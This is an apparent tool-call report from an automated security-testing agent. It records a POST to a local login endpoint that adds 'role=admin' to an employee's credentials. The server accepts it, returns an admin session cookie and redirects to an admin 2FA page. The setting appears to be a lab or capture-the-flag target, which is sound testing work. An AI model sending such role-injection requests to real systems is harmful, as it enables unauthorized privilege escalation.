# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2
- **Identifier**: login_role_admin_capture_cooki
- **Call ID**: 3KuE4Bz3K20bGCRn6f34tiZYuJE

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
concurrent: 1
delay-seconds: 0
https: auto
max-body-size: 2048
method: GET
packet: |-
    POST {{PATH}} HTTP/1.1
    Host: 127.0.0.1:5003
    Content-Type: application/x-www-form-urlencoded
    Content-Length: 44
    Connection: close

    username=emp&password=password1&role=admin
paths: /login
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 1
[info] Concurrency: 1, Delay: 0.00s, Timeout: 10s
[info] Starting sequential batch requests...
[info] [1/1] /login -> Status: 200, Size: 67 bytes
[info] === Batch Request Summary ===
[info] Total: 1, Success: 1, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-249560009.txt
[info] === Batch HTTP Request Results ===
Total Requests: 1
Successful: 1
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /login
Status: 200
Size: 67 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 14 Dec 2026 08:34:19 GMT
Content-Type: application/json
Vary: Cookie
Set-Cookie: session=eyJyb2xlIjoiYWRtaW4ifQ.atXWCw.97OSOqjyrtb1o5uiH0crmBiuM9g; HttpOnly; Path=/
Connection: close
Content-Length: 67

{
  "message": "",
  "redirect": "/admin/2fa",
  "success": true
}



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /login                                             200      67        
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
